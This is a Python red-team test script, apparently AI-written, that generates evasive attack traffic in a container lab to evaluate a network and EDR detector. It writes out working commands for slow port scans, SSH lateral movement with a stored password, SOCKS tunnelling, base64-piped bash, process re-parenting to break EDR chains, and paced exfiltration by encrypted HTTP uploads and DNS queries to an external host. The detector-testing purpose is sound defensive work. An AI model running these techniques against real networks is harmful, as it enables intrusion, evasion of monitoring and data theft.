"""
ent_red.py -- red-team test capture (netRed*) with evasive techniques taken from the claude-red skills. (Claude)

Same lab, runner, labels and benign load as ent_caldera_net.py; only the abilities differ. None of them is in any
training or test capture. It is a detector test: never use a netRed capture for training or threshold tuning.
  c2-frameworks      lowslow: implant sleeps 45-110 s (sleep 60 / jitter 40% advice)
  recon              slowscan (/dev/tcp, one try every 4-12 s), dnsrecon (PTR sweep), webslow (browser UA, paced)
  lateral-movement   mux (one SSH connection, many commands), socks (tunnel through a workstation), slowssh
  data-exfiltration  drip (small AES chunks, browser UA, paced), dnsdrip (few slow queries), stream (one throttled upload)
  edr-evasion        orphan*: the tool is started by a process that was re-parented away from the implant, so the
                     process chain in the EDR events is broken. The runner stores its pid in incidents.jsonl
                     (extra_roots) so that the label stays right.
Not covered: raw-socket techniques (SYN scan, ICMP exfiltration), because the EDR has no connect event to label them.

Usage: python3 ent_red.py ent/<run> <seed> [lanes=5] [warmup_s=600] [rest_s=180]     (FAMILY_COUNTS as usual)
       python3 ent_red.py smoke        run every ability for up to 25 s on ent-ws21, only while no capture runs
"""
import base64
import random
import re
import subprocess
import sys
import threading
import time

import ent_caldera_net as N

LAN, EXT, SSHO, PW, others = N.LAN, N.EXT, N.SSHO, N.PW, N.others
UA = "-A 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'"
SSH = f"sshpass -p '{PW}' ssh {SSHO}"


def sh(script):
    """Caldera deletes newlines and handles quotes badly, so the script goes in as base64."""
    return f"echo {base64.b64encode(script.encode()).decode()}|base64 -d|bash"


def orphan(script, r):
    f = f"/tmp/.o{r.randrange(10**8)}"
    body = base64.b64encode(f"{script}\ntouch {f}.done\n".encode()).decode()
    return sh(f"echo {body}|base64 -d>{f}.sh\n( (sleep 5; exec bash {f}.sh) >/dev/null 2>&1 & )\n"
              f"for i in $(seq 180); do [ -e {f}.done ] && break; sleep 2; done; rm -f {f}.sh {f}.done")


def targets(r, me, k):
    pairs = [(h, p) for h in [10, 11, 12, 53] + [w for w in N.WS if w != me] for p in (22, 80, 443, 445, 3306, 3389, 8080)]
    return r.sample(pairs, k)


def slowscan(r, me):
    return sh("\n".join(f"timeout 1 bash -c '</dev/tcp/{LAN}.{h}/{p}' 2>/dev/null; sleep {r.randint(4, 12)}" for h, p in targets(r, me, 36)))


def dnsrecon(r, me):
    names = r.sample("dc01 vpn mail files jira git db01 backup intranet proxy ldap kdc wiki print".split(), 8)
    q = [f"-x {LAN}.{h}" for h in r.sample(range(1, 90), 30)] + [f"{n}.example.org" for n in names]
    r.shuffle(q)
    return sh("\n".join(f"dig +short +time=1 +tries=1 {x} @{LAN}.53 >/dev/null; sleep {r.choice([0.5, 1, 3])}" for x in q))


def webslow(r, me):
    words = r.sample("admin backup config login setup api .git/config .env server-status phpinfo.php console upload old test".split(), 10)
    urls = [f"http://{LAN}.{h}/{w}" for w in words for h in (10, 12)]
    r.shuffle(urls)
    return sh("\n".join(f"curl -s -m 5 -o /dev/null {UA} {u}; sleep {r.randint(5, 18)}" for u in urls))


def sweep(r, me):
    return "\n".join(f"nc -z -w1 {LAN}.{h} {p}; sleep {r.choice([0.2, 1])}" for h, p in targets(r, me, 40))


def mux(r, me):
    a, c = others(r, me, 1)[0], f"/tmp/.m{r.randrange(10**6)}"
    m = f"-o ControlMaster=auto -o ControlPersist=60 -o ControlPath={c}"
    cmds = r.sample(["id", "ls -la /home", "ps aux", "cat /etc/passwd", "ss -tn", "find /etc -maxdepth 1", "df -h"], 5)
    return sh("\n".join(f"{SSH} -n {m} staff@{LAN}.{a} '{x}' >/dev/null; sleep {r.randint(5, 35)}" for x in cmds)
              + f"\nssh {SSHO} -O exit -o ControlPath={c} staff@{LAN}.{a}")


def socks(r, me):
    a, port = others(r, me, 1)[0], r.randint(20000, 40000)
    urls = [f"http://{LAN}.{r.choice([10, 12])}/{w}" for w in r.sample("index login docs api admin config status".split(), 6)]
    return sh(f"{SSH} -fN -D 127.0.0.1:{port} staff@{LAN}.{a}\n"
              + "\n".join(f"curl -s -m 8 -o /dev/null {UA} --socks5 127.0.0.1:{port} {u}; sleep {r.randint(4, 20)}" for u in urls)
              + f"\npkill -f 'D 127.0.0.1:{port}'")


def slowssh(r, me):
    n = r.randint(5, 60) * 1000
    return sh("\n".join(f"head -c {n} /dev/urandom | {SSH} staff@{LAN}.{h} 'cat > /tmp/.c; ls -la /tmp/.c; rm -f /tmp/.c'; sleep {r.randint(40, 80)}"
                        for h in others(r, me, 4)))


def spread(r, me):
    return "\n".join(f"head -c {r.randint(50, 900)}000 /dev/urandom | {SSH} staff@{LAN}.{h} 'cat > /tmp/.c; id; rm -f /tmp/.c'; sleep {r.randint(2, 15)}"
                     for h in others(r, me, 4))


def _aes(size):
    return f"head -c {size} /dev/urandom | openssl enc -aes-256-cbc -pbkdf2 -pass pass:k"


def drip(r, me):
    sni, ip = r.choice(["www.example.com", "cdn.example.net", "backup.example.com"]), f"{EXT}.{r.choice([80, 81])}"
    return sh("\n".join(f"{_aes(r.randint(2000, 20000))} | curl -sk -m 20 -o /dev/null {UA} --resolve {sni}:443:{ip} -X POST "
                        f"--data-binary @- https://{sni}/upload; sleep {r.randint(10, 32)}" for _ in range(16)))


def dnsdrip(r, me):
    dom = r.choice(["img-static", "telemetry-eu", "assets-sync"]) + ".example.org"
    lab = lambda: "".join(r.choices("abcdefghijklmnopqrstuvwxyz234567", k=r.randint(18, 30)))
    return sh("\n".join(f"dig +short +time=1 +tries=1 {r.choice(['TXT', 'A', 'CNAME'])} {lab()}.{dom} @{LAN}.53 >/dev/null; sleep {r.randint(8, 24)}"
                        for _ in range(20)))


def stream(r, me):
    size, rate = r.randint(2000, 8000), r.choice([20, 40, 80])
    return sh(f"{_aes(min(size, rate * 300) * 1000)} | curl -sk -m 380 -o /dev/null {UA} --limit-rate {rate}k -X POST -T - https://{EXT}.{r.choice([80, 81])}/upload")


def smash(r, me):
    return "\n".join(f"{_aes(r.randint(100, 800) * 1000)} | curl -s -m 20 -o /dev/null -X POST --data-binary @- http://{EXT}.{r.choice([80, 81])}/upload; "
                     f"sleep {r.randint(0, 8)}" for _ in range(14))


N.VARIANTS = {
    "recon_scan": [("slowscan", slowscan, "test"), ("dnsrecon", dnsrecon, "test"), ("webslow", webslow, "test"),
                   ("orphanscan", lambda r, me: orphan(sweep(r, me), r), "test")],
    "lateral_movement": [("mux", mux, "test"), ("socks", socks, "test"), ("slowssh", slowssh, "test"),
                         ("orphanssh", lambda r, me: orphan(spread(r, me), r), "test")],
    "exfiltration": [("drip", drip, "test"), ("dnsdrip", dnsdrip, "test"), ("stream", stream, "test"),
                     ("orphanexf", lambda r, me: orphan(smash(r, me), r), "test")],
    "c2_tasking_beacon": [("lowslow", N.c2_tasks, "test")],
}
_plan, _incident = N.plan, N.incident


def plan(*a, **k):
    todo = _plan(*a, **k)
    for x in todo:
        if x["variant"] == "lowslow":
            x.update(sleep_min=45, sleep_max=110, dwell=540)
    return todo


def incident(x, *a):
    def watch():
        while "t1" not in x:
            m = re.search(r"echo (\S+)\|", x.get("command", ""))
            f = m and re.search(r"/tmp/\.o\d+\.sh", base64.b64decode(m[1]).decode())
            pids = f and N.EC.sh("pgrep", "-f", f"^bash {re.escape(f[0])}$").stdout.split()
            if pids:
                x["extra_roots"] = [int(p) for p in pids]
                return
            time.sleep(1)
    if x["variant"].startswith("orphan"):
        threading.Thread(target=watch, daemon=True).start()
    _incident(x, *a)


N.plan, N.incident = plan, incident


def smoke():
    def one(fam, name, build):
        ws = 21
        cmd = build(random.Random(name), ws)
        p = subprocess.run(["docker", "exec", f"ent-ws{ws}", "timeout", "25", "sh", "-c", cmd], capture_output=True, text=True)
        print(f"SMOKE {fam}/{name} rc={p.returncode} out={p.stdout.strip()[-120:]!r} err={p.stderr.strip()[-200:]!r}", flush=True)
    ts = [threading.Thread(target=one, args=(f, n, b)) for f, vs in N.VARIANTS.items() for n, b, _ in vs]
    for t in ts:
        t.start()
    for t in ts:
        t.join()


if __name__ == "__main__":
    if sys.argv[1] == "smoke":
        smoke()
    else:
        out, seed = sys.argv[1:3]
        N.main(out, "test", seed, 0, *(sys.argv[3:] or ["5", "600", "180"]))
